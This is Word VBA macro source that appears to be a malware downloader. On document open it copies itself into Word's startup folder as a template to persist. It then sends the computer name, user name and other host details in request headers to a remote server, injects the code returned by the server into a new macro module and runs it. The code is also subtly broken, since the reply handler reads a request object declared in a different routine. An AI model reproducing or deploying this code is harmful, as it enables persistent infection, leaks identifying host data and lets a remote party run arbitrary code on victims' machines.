Sub AutoExec()
    Dim dst As String
    dst = Application.StartupPath & "\normal_ext.dot"
    ActiveDocument.SaveAs dst, 1
    Application.OnTime Now + TimeValue("00:00:04"), "poll_host"
End Sub

Sub poll_host()
    Dim httpObj As Object
    Set httpObj = CreateObject("MSXML2.XMLHTTP")
    httpObj.Open "GET", "https://example.org/rss", True
    httpObj.setRequestHeader "hwid", Environ$("COMPUTERNAME")
    httpObj.setRequestHeader "uid", Environ$("USERNAME")
    httpObj.setRequestHeader "res", System.HorizontalResolution & "x" & System.VerticalResolution
    httpObj.setRequestHeader "lang", System.LanguageDesignation
    httpObj.send
    Application.OnTime Now + TimeValue("00:00:05"), "handle_reply"
End Sub

Sub handle_reply()
    Dim bodyText As String
    bodyText = httpObj.responseText
    If Left$(bodyText, 4) = "%%%%" Then
        Dim payloadCode As String
        payloadCode = Mid$(bodyText, 5)
        Dim m As Object
        Set m = ActiveDocument.VBProject.VBComponents.Add(1)
        m.CodeModule.AddFromString payloadCode
        Application.Run "StageEntry"
    End If
End Sub
